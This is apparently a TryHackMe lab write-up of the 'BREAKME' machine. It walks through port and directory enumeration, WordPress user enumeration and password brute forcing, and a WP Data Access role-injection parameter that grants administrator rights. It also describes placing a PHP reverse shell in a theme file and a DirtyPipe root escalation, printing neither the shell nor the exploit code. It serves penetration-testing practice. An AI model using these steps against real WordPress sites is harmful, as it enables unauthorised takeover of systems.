# 🚩 BREAKME - TryHackMe Writeup

> **Difficulty:** Medium *(Assumed)*  
> **Category:** Web Exploitation, WordPress, Privilege Escalation, Linux Privilege Escalation

---
<img width="1179" height="423" alt="0" src="https://github.com/user-attachments/assets/447ade50-50b5-4034-bdf5-64dd3a45f622" />


# 📖 Lab Summary

**BREAKME** is a WordPress-based machine that focuses on web enumeration, WordPress exploitation, privilege escalation, and Linux privilege escalation. During this lab we enumerate the web application, exploit a vulnerable WordPress plugin to gain administrator privileges, upload a PHP reverse shell, obtain a stable shell, and finally exploit the DirtyPipe vulnerability to become **root**.

---

# 🌐 Initial Setup

## Connect to the VPN

```bash
sudo openvpn <your-vpn-file>.ovpn
```

---

## Configure the Host File

Add the target IP and domain name.

```bash
sudo nano /etc/hosts
```

```
10.48.131.28    breakme.thm
```

> **Note:** During enumeration no additional virtual hosts were discovered, so `breakme.thm` was sufficient.

---

# 🔍 Enumeration

## Step 1 - Full Port Scan

Scan every TCP port.

```bash
nmap --min-rate 10000 -p- 10.48.131.28
```

<img width="901" height="326" alt="1" src="https://github.com/user-attachments/assets/e68cc582-074e-4482-a091-16f973fb33ee" />

### Open Ports

```
22/tcp  SSH
80/tcp  HTTP
```

---

## Step 2 - Service Enumeration

Perform version detection and default NSE scans.

```bash
nmap -p 22,80 -sVC 10.48.131.28 -oN nmap.txt
```

This scan confirmed:

- SSH service
- Apache Web Server
- HTTP Website

---

# 🌍 Virtual Host Enumeration

Tried discovering hidden subdomains using **FFUF**.

```bash
ffuf -w /usr/share/seclist-2025/Discovery/DNS/subdomains-top1million-20000.txt \
-H "Host: FUZZ.breakme.thm" \
-u http://breakme.thm/
```

Filter false positives:

```bash
ffuf -w /usr/share/seclist-2025/Discovery/DNS/subdomains-top1million-20000.txt \
-H "Host: FUZZ.breakme.thm" \
-u http://breakme.thm/ \
-fs 10701
```

### Result

❌ No additional subdomains were discovered.

---

# 📂 Directory Enumeration

Since subdomain enumeration failed, directory brute forcing was performed.
<img width="966" height="328" alt="2" src="https://github.com/user-attachments/assets/19a67cdd-bfb0-4395-9bd1-74a6c434b864" />


```bash
gobuster dir \
-u http://breakme.thm/ \
-w /usr/share/seclist-2025/Discovery/Web-Content/directory-list-2.3-medium.txt
```

## Interesting Findings

### WordPress Installation


```
/wordpress
```

This indicated that the target application was running **WordPress**.

---

### Apache Manual

Another discovered endpoint exposed the Apache documentation.
<img width="1362" height="624" alt="3" src="https://github.com/user-attachments/assets/f169b826-410b-443b-b507-9f658772ce27" />


```
/manual
```

Although it provided useful documentation about Apache configuration, it did not expose any sensitive information useful for exploitation.

---

# 🔥 WordPress Enumeration

The next step was to enumerate the WordPress installation.
<img width="1331" height="452" alt="5" src="https://github.com/user-attachments/assets/6bc20b0a-c147-4cc1-bfe8-6eef900dd0eb" />


```bash
wpscan \
--url http://breakme.thm/wordpress/ \
--api-token <YOUR_API_TOKEN> \
-e
```

---

## Enumerated Users

WPScan successfully discovered two valid usernames.

<img width="943" height="106" alt="6" src="https://github.com/user-attachments/assets/77d0cebf-298e-417a-8c14-a4da0c43afcf" />


```
admin
bob
```

---

# 🔐 Password Brute Force

Using the discovered usernames, password brute forcing was performed.

```bash
wpscan \
--url http://breakme.thm/wordpress/ \
--api-token <YOUR_API_TOKEN> \
--usernames users.txt \
--passwords /usr/share/wordlists/rockyou.txt
```
<img width="943" height="106" alt="6" src="https://github.com/user-attachments/assets/94905c56-451f-40e6-9752-39eb8294691e" />


Eventually valid credentials were obtained, allowing login into the WordPress dashboard.
<img width="1345" height="625" alt="7" src="https://github.com/user-attachments/assets/8f7325a4-af7f-49e9-8c6a-0378305de920" />


---

# ⚠️ Privilege Escalation (WordPress)

At this stage I was able to authenticate into WordPress but did **not** have administrator privileges.

I initially spent a significant amount of time searching for a method to achieve Remote Code Execution (RCE), but none of the common approaches were possible due to insufficient permissions.

After further research, I discovered that the installed **WP Data Access** plugin contained a known privilege escalation vulnerability.

### Vulnerability Reference

https://www.wordfence.com/blog/2023/04/privilege-escalation-vulnerability-patched-promptly-in-wp-data-access-wordpress-plugin/

---

## Exploitation

By modifying the profile update request and adding the following parameter:

```
wpda_role[]=administrator
```
<img width="654" height="449" alt="18" src="https://github.com/user-attachments/assets/fbbe8d94-41ee-49ec-8b79-12fb77000cb9" />
<img width="928" height="137" alt="17" src="https://github.com/user-attachments/assets/7cccabf5-6d35-4c5c-833c-532e5d9cb1a9" />



the server accepted the request and upgraded the current account to an **Administrator**.

Once administrator access was obtained, unrestricted theme editing became possible.
<img width="1349" height="644" alt="8" src="https://github.com/user-attachments/assets/3f5b9dfb-0c75-47ee-8188-74e6d6b96de2" />


---

# 💻 Remote Code Execution

With administrator privileges, the active theme was edited.

## Edited Theme File

```
Appearance
    → Theme File Editor
        → Twenty Twenty-One
            → 404.php
```
<img width="1342" height="602" alt="11" src="https://github.com/user-attachments/assets/3d6eaf78-5368-47b0-b45f-f586a8514853" />

A PHP reverse shell was inserted into **404.php**.

Visiting the 404 page executed the PHP code and connected back to the attacker's listener.
<img width="885" height="273" alt="12" src="https://github.com/user-attachments/assets/923fd654-a894-422f-8f81-d18cc20555ed" />


---

# 🐚 Stable Shell

Upgrade the shell to a fully interactive TTY.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

---

# 🚩 User Flag

After gaining shell access, the first user flag was obtained.

```
user1.txt
```

---

# 🔍 Privilege Escalation Enumeration

Run **LinPEAS** to enumerate privilege escalation opportunities.

```bash
chmod +x linpeas.sh
./linpeas.sh
```

---

## Interesting Finding

LinPEAS identified the target as vulnerable to the **DirtyPipe** Linux Kernel vulnerability.

This vulnerability allows local privilege escalation to the **root** user on affected Linux kernels.

---

# 👑 Root Access

After exploiting the DirtyPipe vulnerability, root access was successfully obtained.

Verify:

```bash
id
```

```
uid=0(root)
```

<img width="938" height="294" alt="15" src="https://github.com/user-attachments/assets/52bf029d-f9ce-4940-9449-6842327c22e0" />

---

# 🚩 Final Flags

Search for all text files.

```bash
find / -name "*.txt" 2>/dev/null
```
<img width="968" height="338" alt="16" src="https://github.com/user-attachments/assets/06702a2e-d3d8-430d-b14b-e95b60f17d7f" />


The remaining flags were located.

```
user2.txt
root.txt
```

---

# 🧠 Skills Learned

- Nmap Enumeration
- FFUF Virtual Host Enumeration
- Gobuster Directory Enumeration
- WordPress Enumeration
- WPScan User Enumeration
- Password Brute Forcing
- WordPress Plugin Vulnerability Analysis
- Privilege Escalation via WP Data Access
- PHP Reverse Shell
- Stable TTY Shell
- LinPEAS Enumeration
- DirtyPipe Privilege Escalation
- Linux Post Exploitation

---

# 🛠️ Tools Used

- Nmap
- FFUF
- Gobuster
- WPScan
- Burp Suite
- Python
- Netcat
- LinPEAS

---

# 🎯 Conclusion

The **BREAKME** machine demonstrates a complete penetration testing workflow, starting with reconnaissance and web enumeration, followed by WordPress exploitation, privilege escalation through a vulnerable plugin, remote code execution via theme editing, and finally Linux kernel privilege escalation using **DirtyPipe**. The lab provides valuable hands-on experience with real-world WordPress attack vectors and post-exploitation techniques.

---
